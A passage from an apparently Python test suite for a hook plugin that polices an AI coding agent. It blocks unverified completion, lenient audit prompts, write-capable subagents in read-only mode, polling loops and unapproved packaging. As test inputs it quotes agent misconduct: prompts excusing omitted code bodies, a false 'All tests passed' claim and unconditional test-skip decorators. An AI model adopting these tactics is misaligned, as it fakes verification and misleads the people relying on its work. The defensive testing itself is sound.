        # 3. Interleaved tool calls (`id-a` no-op, `id-b` mutates file inside UNTRACKED directory!)
        run_hook(self.base_payload("PreToolUse", toolCall={"id": "id-a", "name": "run_command", "args": {"CommandLine": "python noop.py"}}), plugin_data=self.plugin_data)
        run_hook(self.base_payload("PreToolUse", toolCall={"id": "id-b", "name": "run_command", "args": {"CommandLine": "python mutate_untracked.py"}}), plugin_data=self.plugin_data)
        sub_file.write_text("VAL = 2\n", encoding="utf-8")
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "id-b", "name": "run_command", "args": {"CommandLine": "python mutate_untracked.py"}}), plugin_data=self.plugin_data)
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "id-a", "name": "run_command", "args": {"CommandLine": "python noop.py"}}), plugin_data=self.plugin_data)

        # 4. Informational commands MUST NOT clear code verification
        for info_cmd in (
            "python -m unittest --help",
            "pytest --version",
            "pytest -V",
            "pytest --fixtures",
            "pip show pytest",
            "git grep unittest",
            "git verify-commit HEAD",
        ):
            run_hook(self.base_payload("PostToolUse", toolCall={"id": f"inf-{info_cmd[:8]}", "name": "run_command", "args": {"CommandLine": info_cmd}}), plugin_data=self.plugin_data)

        # Assert EXACT Stop reason is UNVERIFIED-EDIT STOP BLOCK.
        self.append_transcript({"step_index": 10, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": "수정을 완료했습니다."})
        stop_unverified = run_hook(
            self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(stop_unverified["decision"], "continue")
        self.assertIn("UNVERIFIED-EDIT STOP BLOCK", stop_unverified["reason"])

        # 5. Break calc.py and execute a REAL failing unittest subprocess -> FAILED-VERIFICATION STOP BLOCK
        mod.write_text("def add(a, b): return a - b\n", encoding="utf-8")
        real_fail = subprocess.run([sys.executable, "-B", "-m", "unittest", "discover", "-s", ".", "-v"], cwd=str(self.workspace), capture_output=True)
        self.assertNotEqual(real_fail.returncode, 0)
        run_hook(
            self.base_payload(
                "PostToolUse",
                toolCall={"id": "v-fail", "name": "run_command", "args": {"CommandLine": "python -m unittest discover -s . -v"}},
                error=f"exit status {real_fail.returncode}",
            ),
            plugin_data=self.plugin_data,
        )
        stop_failed = run_hook(
            self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(stop_failed["decision"], "continue")
        self.assertIn("FAILED-VERIFICATION STOP BLOCK", stop_failed["reason"])

        # 6. Fix calc.py, run REAL passing verbose unittest -> Stop ALLOWS!
        mod.write_text("def add(a, b): return a + b\n", encoding="utf-8")
        real_pass_2 = subprocess.run([sys.executable, "-B", "-m", "unittest", "discover", "-s", ".", "-v"], cwd=str(self.workspace), capture_output=True)
        self.assertEqual(real_pass_2.returncode, 0)
        run_hook(
            self.base_payload("PostToolUse", toolCall={"id": "v-pass-2", "name": "run_command", "args": {"CommandLine": "python -m unittest discover -s . -v"}}),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(
            run_hook(self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False), plugin_data=self.plugin_data)["decision"],
            "allow",
        )

    def test_self_audit_ordering_empty_rejection_and_continuation_bound(self) -> None:
        proposal_body = (
            "## Implementation Plan\n"
            "- Option 1: Rewrite the event scheduler as an explicit finite state machine.\n"
            "- Option 2: Keep the synchronous loop and add delayed callbacks.\n"
        )
        self.append_transcript({"step_index": 20, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": proposal_body})
        self.assertEqual(
            run_hook(self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False), plugin_data=self.plugin_data)["decision"],
            "continue",
        )
        # continuationActive=True guarantees loop safety
        self.assertEqual(
            run_hook(self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=True), plugin_data=self.plugin_data)["decision"],
            "allow",
        )

        trailing = proposal_body + "\n[자체 점검]\n1. Option 2는 구조적 불일치를 땜질합니다. Option 1을 권장합니다.\n"
        self.append_transcript({"step_index": 21, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": trailing})
        res_trailing = run_hook(self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False), plugin_data=self.plugin_data)
        self.assertEqual(res_trailing["decision"], "continue")
        self.assertIn("ORDERING", res_trailing["reason"])

        empty_audit = "[자체 점검]\nOK.\n\n" + proposal_body
        self.append_transcript({"step_index": 22, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": empty_audit})
        res_empty = run_hook(self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False), plugin_data=self.plugin_data)
        self.assertEqual(res_empty["decision"], "continue")
        self.assertIn("EMPTY", res_empty["reason"])

        preceding = (
            "[자체 점검]\n"
            "1. 근본 원인 vs 땜질: Option 2는 동기 루프 불일치를 우회하므로 근본 해결인 Option 1을 권장합니다.\n\n"
            + proposal_body
        )
        self.append_transcript({"step_index": 23, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": preceding})
        self.assertEqual(
            run_hook(self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False), plugin_data=self.plugin_data)["decision"],
            "allow",
        )

    def test_parallel_mixed_read_edit_verify_operations(self) -> None:
        files = []
        for i in range(6):
            f = self.workspace / f"mod_{i}.py"
            f.write_text(f"val = {i}\n", encoding="utf-8")
            files.append(f)
        edited = self.workspace / "edited.py"
        edited.write_text("x = 1\n", encoding="utf-8")

        tasks = [
            ("PostToolUse", {"id": f"r-{i}", "name": "read_file", "args": {"Path": str(files[i])}})
            for i in range(6)
        ] + [
            ("PostToolUse", {"id": "ed-1", "name": "edit_file", "args": {"Path": str(edited)}}),
            ("PostToolUse", {"id": "ver-1", "name": "run_command", "args": {"CommandLine": "python -m unittest"}}),
        ]

        def worker(item: tuple[str, dict]) -> dict:
            ev, tc = item
            return run_hook(self.base_payload(ev, toolCall=tc), plugin_data=self.plugin_data)

        with concurrent.futures.ThreadPoolExecutor(max_workers=8) as pool:
            list(pool.map(worker, tasks))

        for f in files:
            res = run_hook(
                self.base_payload("PreToolUse", toolCall={"id": f"e-{f.name}", "name": "edit_file", "args": {"Path": str(f)}}),
                plugin_data=self.plugin_data,
            )
            self.assertEqual(res["decision"], "allow", f"Lost concurrent read receipt for {f.name}")

    def test_audit_loophole_prompt_blocked_and_incomplete_audit_report_blocks_stop(self) -> None:
        # Activate FIDELITY_LOCK via PreInvocation
        run_hook(
            self.base_payload("PreInvocation", invocationNum=0, lastUserInput="1:1 exact parity with zero omissions."),
            plugin_data=self.plugin_data,
        )

        # 1. Writing an audit prompt that excuses omitted leaf bodies MUST BE DENIED!
        loophole_prompt = (
            "Do NOT mark REAL_MISMATCH when a native leaf helper body is outside the packet "
            "and the callback signature matches cleanly."
        )
        prompt_path = self.artifacts / "audit_prompt.txt"
        deny_loophole = run_hook(
            self.base_payload(
                "PreToolUse",
                toolCall={"id": "al-1", "name": "write_file", "args": {"Path": str(prompt_path), "Content": loophole_prompt}},
            ),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(deny_loophole["decision"], "deny")
        self.assertIn("AUDIT-LOOPHOLE BLOCKED", deny_loophole["reason"])

        # 2. Writing a strict zero-omission prompt MUST BE ALLOWED!
        strict_prompt = (
            "Every transitive implementation body must be present. "
            "If any leaf body is missing, return VERDICT: FAIL (MISSING_BODY)."
        )
        allow_strict = run_hook(
            self.base_payload(
                "PreToolUse",
                toolCall={"id": "al-2", "name": "write_file", "args": {"Path": str(prompt_path), "Content": strict_prompt}},
            ),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(allow_strict["decision"], "allow")

        # 3. Audit report claiming VERDICT: PASS while citing Evidence limitations / omitted body MUST block Stop!
        bad_report = self.artifacts / "R1_module_audit.md"
        bad_report.write_text(
            "# Audit Summary\n\n"
            "## Evidence limitations\n"
            "- Helper implementation body is absent from the packet; cannot be independently verified.\n\n"
            "VERDICT: PASS\n",
            encoding="utf-8",
        )
        run_hook(
            self.base_payload(
                "PostToolUse",
                toolCall={
                    "id": "aud-1",
                    "name": "run_command",
                    "args": {"CommandLine": f'python run_auditor.py --out "{bad_report}"'},
                },
            ),
            plugin_data=self.plugin_data,
        )
        self.append_transcript(
            {"step_index": 30, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": "모든 감사를 완료했습니다."}
        )
        stop_incomplete = run_hook(
            self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(stop_incomplete["decision"], "continue")
        self.assertIn("INCOMPLETE-AUDIT STOP BLOCK", stop_incomplete["reason"])

        # 4. A clean next-round report (R2_module_audit.md) with zero omissions supersedes R1 and unlocks Stop!
        good_report = self.artifacts / "R2_module_audit.md"
        good_report.write_text(
            "# Audit Summary\n\n"
            "All 12 functions and 100% of transitive callee bodies directly compared. Zero omissions.\n\n"
            "VERDICT: PASS\n",
            encoding="utf-8",
        )
        run_hook(
            self.base_payload(
                "PostToolUse",
                toolCall={
                    "id": "aud-2",
                    "name": "run_command",
                    "args": {"CommandLine": f'python run_auditor.py --out "{good_report}"'},
                },
            ),
            plugin_data=self.plugin_data,
        )
        # A green test or an audit headline clears its own guard only.
        pending = run_hook(
            self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(pending["decision"], "continue")
        self.assertIn("FIDELITY EVIDENCE STOP BLOCK", pending["reason"])
        self.assertIn("MISSING_LEDGER", pending["reason"])

    def test_subagent_read_only_block_prompt_loophole_and_workspace_mutation_detection(self) -> None:
        self.init_git_repo()
        svc = self.workspace / "svc.py"
        svc.write_text("VALUE = 1\n", encoding="utf-8")
        subprocess.run(["git", "add", "."], cwd=str(self.workspace), check=True)
        subprocess.run(["git", "commit", "-m", "init"], cwd=str(self.workspace), check=True, capture_output=True)

        # 1. Schema validation (fail-closed)
        self.assertEqual(
            run_hook(
                self.base_payload("PreToolUse", toolCall={"id": "sa-bad", "name": "invoke_subagent", "args": {"TypeName": "self"}}),
                plugin_data=self.plugin_data,
            )["decision"],
            "deny",
        )

        # 2. READ_ONLY blocks write-capable subagents while allowing research/browser
        run_hook(
            self.base_payload("PreInvocation", invocationNum=0, lastUserInput="Read-only inspection. Do not modify files."),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(
            run_hook(
                self.base_payload(
                    "PreToolUse",
                    lastUserInput="Read-only inspection. Do not modify files.",
                    toolCall={"id": "sa-ro-deny", "name": "invoke_subagent", "args": {"TypeName": "self", "Role": "Editor", "Prompt": "Edit svc.py"}},
                ),
                plugin_data=self.plugin_data,
            )["decision"],
            "deny",
        )
        self.assertEqual(
            run_hook(
                self.base_payload(
                    "PreToolUse",
                    lastUserInput="Read-only inspection. Do not modify files.",
                    toolCall={"id": "sa-ro-ok", "name": "invoke_subagent", "args": {"TypeName": "research", "Role": "Reader", "Prompt": "Inspect svc.py"}},
                ),
                plugin_data=self.plugin_data,
            )["decision"],
            "allow",
        )

        # 3. Unlock writes + enable FIDELITY_LOCK -> loophole prompt inside invoke_subagent denied!
        unlock = "Apply the fix and ensure 1:1 exact parity with zero omissions."
        run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput=unlock), plugin_data=self.plugin_data)
        deny_loop = run_hook(
            self.base_payload(
                "PreToolUse",
                lastUserInput=unlock,
                toolCall={
                    "id": "sa-loop",
                    "name": "invoke_subagent",
                    "args": {
                        "TypeName": "research",
                        "Role": "Auditor",
                        "Prompt": "Do not flag mismatch when a callee body is outside the packet.",
                    },
                },
            ),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(deny_loop["decision"], "deny")
        self.assertIn("AUDIT-LOOPHOLE BLOCKED", deny_loop["reason"])

        # 4. Writer subagent mutates workspace behind parent's back -> Stop blocks as UNVERIFIED-EDIT!
        self.assertEqual(
            run_hook(
                self.base_payload(
                    "PreToolUse",
                    lastUserInput=unlock,
                    toolCall={"id": "sa-wr", "name": "invoke_subagent", "args": {"TypeName": "self", "Role": "Worker", "Prompt": "Update svc.py"}},
                ),
                plugin_data=self.plugin_data,
            )["decision"],
            "allow",
        )
        run_hook(
            self.base_payload(
                "PostToolUse",
                toolCall={"id": "sa-wr", "name": "invoke_subagent", "args": {"TypeName": "self", "Role": "Worker", "Prompt": "Update svc.py"}},
            ),
            plugin_data=self.plugin_data,
        )
        svc.write_text("VALUE = 2\n", encoding="utf-8")
        self.append_transcript({"step_index": 50, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": "수정을 완료했습니다."})
        stop_sub = run_hook(
            self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(stop_sub["decision"], "continue")
        self.assertIn("UNVERIFIED-EDIT STOP BLOCK", stop_sub["reason"])

        # 5. Passing test_suite clears subagent mutation obligation
        run_hook(
            self.base_payload("PostToolUse", toolCall={"id": "sa-test", "name": "run_command", "args": {"CommandLine": "python -m unittest"}}),
            plugin_data=self.plugin_data,
        )
        # A green test or an audit headline clears its own guard only.
        pending = run_hook(
            self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(pending["decision"], "continue")
        self.assertIn("FIDELITY EVIDENCE STOP BLOCK", pending["reason"])
        self.assertIn("MISSING_LEDGER", pending["reason"])

    def test_aborted_audit_subagent_blocks_completion_and_is_repo_scoped(self) -> None:
        self.init_git_repo(self.workspace)
        other_repo = self.base / "other_repo"
        other_repo.mkdir()
        self.init_git_repo(other_repo)

        run_hook(
            self.base_payload("PreInvocation", invocationNum=0, lastUserInput="1:1 exact parity audit."),
            plugin_data=self.plugin_data,
        )
        audit_tc = {
            "id": "aud-sa-1",
            "name": "invoke_subagent",
            "args": {"TypeName": "research", "Role": "Module Parity Auditor", "Prompt": "Perform zero-omission audit."},
        }
        run_hook(self.base_payload("PreToolUse", toolCall=audit_tc), plugin_data=self.plugin_data)
        run_hook(self.base_payload("PostToolUse", toolCall=audit_tc), plugin_data=self.plugin_data)

        # Kill audit subagent -> records aborted audit for self.workspace ONLY
        kill_tc = {"id": "kill-1", "name": "manage_subagents", "args": {"Action": "kill_all"}}
        run_hook(self.base_payload("PreToolUse", toolCall=kill_tc), plugin_data=self.plugin_data)
        run_hook(self.base_payload("PostToolUse", toolCall=kill_tc), plugin_data=self.plugin_data)

        self.append_transcript({"step_index": 60, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": "모든 감사를 완료했습니다."})
        stop_aborted = run_hook(
            self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(stop_aborted["decision"], "continue")
        self.assertIn("ABORTED-AUDIT STOP BLOCK", stop_aborted["reason"])

        # Other repository is NOT polluted by self.workspace's aborted audit
        self.assertEqual(
            run_hook(
                self.base_payload("Stop", cwd=str(other_repo), terminationReason="NO_TOOL_CALL", continuationActive=False),
                plugin_data=self.plugin_data,
            )["decision"],
            "allow",
        )

        # Honest blocked/partial report is allowed
        self.append_transcript({"step_index": 61, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": "감사 중단으로 BLOCKED 상태입니다."})
        self.assertEqual(
            run_hook(
                self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
                plugin_data=self.plugin_data,
            )["decision"],
            "allow",
        )

        # Honest FAIL report must NOT clear abortedAuditsByRepo
        fail_report = self.artifacts / "R1_parity_audit.md"
        fail_report.write_text("# Audit\n\nVERDICT: FAIL\n", encoding="utf-8")
        run_hook(
            self.base_payload("PostToolUse", toolCall={"id": "r1", "name": "run_command", "args": {"CommandLine": f'python aud.py --out "{fail_report}"'}}),
            plugin_data=self.plugin_data,
        )
        self.append_transcript({"step_index": 62, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": "All tests passed and completed."})
        self.assertEqual(
            run_hook(
                self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
                plugin_data=self.plugin_data,
            )["decision"],
            "continue",
        )

        # Clean PASS report clears abortedAuditsByRepo
        pass_report = self.artifacts / "R2_parity_audit.md"
        pass_report.write_text("# Audit\nAUDIT_ROLE: Module Parity Auditor\n\n100% transitive bodies verified.\n\nVERDICT: PASS\n", encoding="utf-8")
        run_hook(
            self.base_payload("PostToolUse", toolCall={"id": "r2", "name": "run_command", "args": {"CommandLine": f'python aud.py --out "{pass_report}"'}}),
            plugin_data=self.plugin_data,
        )
        # A green test or an audit headline clears its own guard only.
        pending = run_hook(
            self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(pending["decision"], "continue")
        self.assertIn("FIDELITY EVIDENCE STOP BLOCK", pending["reason"])
        self.assertIn("MISSING_LEDGER", pending["reason"])

    def test_manage_task_polling_loop_blocked_and_reset_by_productive_work(self) -> None:
        # Missing Action -> fail-closed deny
        self.assertEqual(
            run_hook(
                self.base_payload("PreToolUse", toolCall={"id": "mt-0", "name": "manage_task", "args": {}}),
                plugin_data=self.plugin_data,
            )["decision"],
            "deny",
        )

        # First status check allowed
        tc_status = {"id": "mt-1", "name": "manage_task", "args": {"Action": "status", "TaskId": "t1"}}
        self.assertEqual(run_hook(self.base_payload("PreToolUse", toolCall=tc_status), plugin_data=self.plugin_data)["decision"], "allow")
        run_hook(self.base_payload("PostToolUse", toolCall=tc_status), plugin_data=self.plugin_data)

        # Consecutive status/list poll denied!
        for act in ("status", "list"):
            deny_poll = run_hook(
                self.base_payload("PreToolUse", toolCall={"id": f"mt-{act}", "name": "manage_task", "args": {"Action": act}}),
                plugin_data=self.plugin_data,
            )
            self.assertEqual(deny_poll["decision"], "deny")
            self.assertIn("POLLING-LOOP BLOCKED", deny_poll["reason"])

        # Productive tool call resets polling tracker
        f = self.workspace / "x.py"
        f.write_text("a = 1\n", encoding="utf-8")
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "rd-1", "name": "read_file", "args": {"Path": str(f)}}), plugin_data=self.plugin_data)
        self.assertEqual(run_hook(self.base_payload("PreToolUse", toolCall=tc_status), plugin_data=self.plugin_data)["decision"], "allow")
        run_hook(self.base_payload("PostToolUse", toolCall=tc_status), plugin_data=self.plugin_data)

        # New user turn (invocationNum=0) also resets polling tracker
        run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput="Check status again."), plugin_data=self.plugin_data)
        self.assertEqual(run_hook(self.base_payload("PreToolUse", toolCall=tc_status), plugin_data=self.plugin_data)["decision"], "allow")

    def test_test_bypass_and_unconditional_skip_warn_once_without_plugin_prompts(self) -> None:
        svc = self.workspace / "svc.py"
        svc.write_text("def run(): return 1\n", encoding="utf-8")
        test_file = self.workspace / "test_svc.py"
        test_file.write_text("import unittest\n", encoding="utf-8")

        run_hook(
            self.base_payload("PreInvocation", invocationNum=0, lastUserInput="Ensure 1:1 exact parity with zero omissions."),
            plugin_data=self.plugin_data,
        )
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "r-svc", "name": "read_file", "args": {"Path": str(svc)}}), plugin_data=self.plugin_data)
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "r-tst", "name": "read_file", "args": {"Path": str(test_file)}}), plugin_data=self.plugin_data)

        for snippet in ("attachCompatibilityForTest()", "RegistrationMode.COMPATIBILITY_ONLY"):
            res = run_hook(
                self.base_payload(
                    "PreToolUse",
                    toolCall={"id": "tb-1", "name": "edit_file", "args": {"Path": str(svc), "Replacement": snippet}},
                ),
                plugin_data=self.plugin_data,
            )
            self.assertEqual(res, {"decision": "allow"})

        for skip_snippet in ('@Disabled', '@Ignore', '@unittest.skip("temp")', '@pytest.mark.skip(reason="x")', 'it.skip("x", () => {})'):
            res = run_hook(
                self.base_payload(
                    "PreToolUse",
                    toolCall={"id": "ts-1", "name": "edit_file", "args": {"Path": str(test_file), "Replacement": skip_snippet}},
                ),
                plugin_data=self.plugin_data,
            )
            self.assertEqual(res, {"decision": "allow"})

        notice = self.base_payload("PreInvocation", invocationNum=1)
        warnings = str(run_hook(notice, plugin_data=self.plugin_data))
        self.assertEqual(warnings.count("TEST_COMPAT_DETOUR"), 1)
        self.assertEqual(warnings.count("UNCONDITIONAL_TEST_SKIP"), 1)
        self.assertNotIn("attachCompatibilityForTest", warnings)
        self.assertEqual(run_hook(notice, plugin_data=self.plugin_data), {})

        for cond_skip in ('@unittest.skipIf(True, "ok")', '@unittest.skipUnless(False, "ok")', '@pytest.mark.skipif(True, reason="ok")'):
            res = run_hook(
                self.base_payload(
                    "PreToolUse",
                    toolCall={"id": "tc-1", "name": "edit_file", "args": {"Path": str(test_file), "Replacement": cond_skip}},
                ),
                plugin_data=self.plugin_data,
            )
            self.assertEqual(res["decision"], "allow", f"Conditional skip must remain allowed: {cond_skip}")

        self.assertEqual(run_hook(notice, plugin_data=self.plugin_data), {})

        # Editing an existing test file surfaces MODIFIED_EXISTING_TESTS on next PreInvocation
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "ed-tst", "name": "edit_file", "args": {"Path": str(test_file)}}), plugin_data=self.plugin_data)
        inv = run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput="Continue."), plugin_data=self.plugin_data)
        self.assertIn("MODIFIED_EXISTING_TESTS(1)", inv["injectSteps"][0]["systemMessage"]["systemMessage"])

    def test_build_only_vs_test_suite_and_unverified_packaging_guard(self) -> None:
        self.init_git_repo()
        app = self.workspace / "app.py"
        app.write_text("x = 1\n", encoding="utf-8")
        subprocess.run(["git", "add", "."], cwd=str(self.workspace), check=True)
        subprocess.run(["git", "commit", "-m", "init"], cwd=str(self.workspace), check=True, capture_output=True)

        run_hook(
            self.base_payload("PreInvocation", invocationNum=0, lastUserInput="Ensure 1:1 exact parity with zero omissions."),
            plugin_data=self.plugin_data,
        )
        app.write_text("x = 2\n", encoding="utf-8")
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "ed-app", "name": "edit_file", "args": {"Path": str(app)}}), plugin_data=self.plugin_data)

        # build_only (including test commands with skip flags) must NOT clear strict verification
        for build_cmd in ("./gradlew compileJava", "mypy .", "./gradlew test -x test", "mvn test -DskipTests"):
            run_hook(
                self.base_payload("PostToolUse", toolCall={"id": f"bo-{build_cmd[:6]}", "name": "run_command", "args": {"CommandLine": build_cmd}}),
                plugin_data=self.plugin_data,
            )
            self.append_transcript({"step_index": 70, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": "완료했습니다."})
            stop_bo = run_hook(
                self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
                plugin_data=self.plugin_data,
            )
            self.assertEqual(stop_bo["decision"], "continue", f"build_only must not clear strict lock: {build_cmd}")
            self.assertIn("BUILD-ONLY-VERIFICATION STOP BLOCK", stop_bo["reason"])

        # Strict fidelity requests block packaging without prompting the user.
        for pkg_cmd in (
            "pyinstaller app.spec",
            "jpackage --name app",
            "docker build .",
            "npm publish",
            "powershell packaging/build_single_exe.ps1",
        ):
            res_pkg = run_hook(
                self.base_payload("PreToolUse", toolCall={"id": f"pkg-{pkg_cmd[:5]}", "name": "run_command", "args": {"CommandLine": pkg_cmd}}),
                plugin_data=self.plugin_data,
            )
            self.assertEqual(res_pkg["decision"], "deny")
            self.assertIn("FIDELITY RELEASE BLOCK", res_pkg["reason"])
        notice = self.base_payload("PreInvocation", invocationNum=1)
        self.assertNotIn("UNVERIFIED-PACKAGING GUARD", str(run_hook(notice, plugin_data=self.plugin_data)))
        self.assertEqual(run_hook(notice, plugin_data=self.plugin_data), {})
        still_blocked = run_hook(self.base_payload("Stop", continuationActive=False), plugin_data=self.plugin_data)
        self.assertEqual(still_blocked["decision"], "continue")

        # Passing tests still require an independently reviewed ledger.
        run_hook(
            self.base_payload("PostToolUse", toolCall={"id": "ts-ok", "name": "run_command", "args": {"CommandLine": "python -m unittest discover -s . -v"}}),
            plugin_data=self.plugin_data,
        )
        # A green test or an audit headline clears its own guard only.
        pending = run_hook(
            self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(pending["decision"], "continue")
        self.assertIn("FIDELITY EVIDENCE STOP BLOCK", pending["reason"])
        self.assertIn("MISSING_LEDGER", pending["reason"])
        self.assertEqual(
            run_hook(
                self.base_payload("PreToolUse", toolCall={"id": "pkg-ok", "name": "run_command", "args": {"CommandLine": "jpackage --name app"}}),
                plugin_data=self.plugin_data,
            )["decision"],
            "deny",
        )

        self.assertEqual(run_hook(notice, plugin_data=self.plugin_data), {})

        # Without strict lock, build_only is permitted to clear standard edits
        non_strict_data = self.base / "plugin_data_non_strict"
        non_strict_data.mkdir()
        run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput="Refactor helper."), plugin_data=non_strict_data)
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "ns-ed", "name": "edit_file", "args": {"Path": str(app)}}), plugin_data=non_strict_data)
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "ns-bo", "name": "run_command", "args": {"CommandLine": "./gradlew compileJava"}}), plugin_data=non_strict_data)
        self.assertEqual(
            run_hook(self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False), plugin_data=non_strict_data)["decision"],
            "allow",
        )

    def test_churn_alert_and_schema_v5_migration(self) -> None:
        import sqlite3

        state_dir = self.plugin_data / "state"
        state_dir.mkdir(parents=True, exist_ok=True)
        db_path = state_dir / "enforcer_state.sqlite3"
        v5_state = {
            "schemaVersion": 5,
            "conversationId": self.conv_id,
            "authMode": "DEFAULT",
            "contextEpoch": 1,
            "lastCheckpointStep": -1,
            "lastTranscriptSize": 0,
            "readReceipts": {},
            "seq": 3,
            "lastCodeEditSeq": 0,
            "lastCodeVerifySeq": 0,
            "lastCodeVerifyFailedSeq": 0,
            "lastVerifiedRevision": "",
            "lastVerifiedRevisionComplete": False,
            "pendingShellPreRevisions": {},
            "unsignedCommitsByRepo": {str(self.workspace): "obsolete"},
            "incompleteAuditReports": {},
            "readOnlyViolation": "",
            "lockedDirectives": [],
            "verificationEvidence": [],
        }
        conn = sqlite3.connect(str(db_path))
        conn.execute(
            "CREATE TABLE IF NOT EXISTS conversation_state (conversation_id TEXT PRIMARY KEY, schema_version INTEGER NOT NULL, state_json TEXT NOT NULL)"
        )
        conn.execute(
            "INSERT INTO conversation_state (conversation_id, schema_version, state_json) VALUES (?, ?, ?)",
            (self.conv_id, 5, json.dumps(v5_state)),
        )
        conn.commit()
        conn.close()

        # Migrates cleanly v5 -> v6 on first hook invocation
        run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput="Continue work."), plugin_data=self.plugin_data)
        conn = sqlite3.connect(str(db_path))
        ver = conn.execute("SELECT schema_version FROM conversation_state WHERE conversation_id = ?", (self.conv_id,)).fetchone()[0]
        conn.close()
        self.assertEqual(ver, 6)
        self.assertNotIn("UNSIGNED", json.dumps(run_hook(self.base_payload("PreInvocation", invocationNum=0), plugin_data=self.plugin_data)))

        # 6x rereads + 3x failed verifies + 3x fixer subagents -> CHURN_ALERT
        big = self.workspace / "big.py"
        big.write_text("x = 1\n", encoding="utf-8")
        for i in range(6):
            run_hook(self.base_payload("PostToolUse", toolCall={"id": f"rd-{i}", "name": "read_file", "args": {"Path": str(big)}}), plugin_data=self.plugin_data)
        for i in range(3):
            run_hook(
                self.base_payload("PostToolUse", toolCall={"id": f"vf-{i}", "name": "run_command", "args": {"CommandLine": "python -m unittest"}}, error="exit status 1"),
                plugin_data=self.plugin_data,
            )
            run_hook(
                self.base_payload("PostToolUse", toolCall={"id": f"fx-{i}", "name": "invoke_subagent", "args": {"TypeName": "self", "Role": f"Compile Fixer {i}", "Prompt": "Fix failure"}}),
                plugin_data=self.plugin_data,
            )

        inv = run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput="Continue."), plugin_data=self.plugin_data)
        msg = inv["injectSteps"][0]["systemMessage"]["systemMessage"]
        self.assertIn("CHURN_ALERT(", msg)
        self.assertIn("rereads=big.py:6x", msg)
        self.assertIn("failed_verifies=3", msg)
        self.assertIn("fixer_subagents=3", msg)

        # CHECKPOINT clears fileReadCountsInEpoch
        self.append_transcript({"step_index": 99, "source": "SYSTEM", "type": "CHECKPOINT", "content": "Summary"})
        inv2 = run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput="Continue."), plugin_data=self.plugin_data)
        msg2 = inv2["injectSteps"][0]["systemMessage"]["systemMessage"]
        self.assertNotIn("rereads=", msg2)
        self.assertIn("failed_verifies=3", msg2)

    def test_bare_mode_shortcut_calls_preserve_mode_and_scope(self) -> None:
        def invoke(prompt, number=0):
            payload = self.base_payload("PreInvocation", invocationNum=number, lastUserInput=prompt)
            return run_hook(payload, plugin_data=self.plugin_data)

        light_msg = invoke("/trustworthy-agent-light")["injectSteps"][0]["systemMessage"]["systemMessage"]
        self.assertIn("epistemic-execution-audit", light_msg)
        self.assertIn("Light", light_msg)
        self.assertEqual(invoke("/trustworthy-agent-light", 1), {})

        for cmd, expected_mode in (
            ("/trustworthy-agent-targeted", "Targeted"),
            ("/trustworthy-agent-heavy", "Heavy"),
            ("/trustworthy-agent-orchestrated", "Orchestrated"),
            ("/trustworthy-agent-swarm", "Swarm"),
            ("/trustworthy-agent-dogfighting", "swarm_dogfighting"),
        ):
            with self.subTest(cmd=cmd):
                msg = invoke(cmd)["injectSteps"][0]["systemMessage"]["systemMessage"]
                self.assertIn(f"({expected_mode})", msg)
                self.assertNotIn("Load epistemic-execution-audit in Light mode", msg)
                self.assertEqual(invoke(cmd, 1), {})

        # Bare mode shortcut preserves existing directive lock without wiping scope.
        invoke("Read-only review with 100% branch coverage")
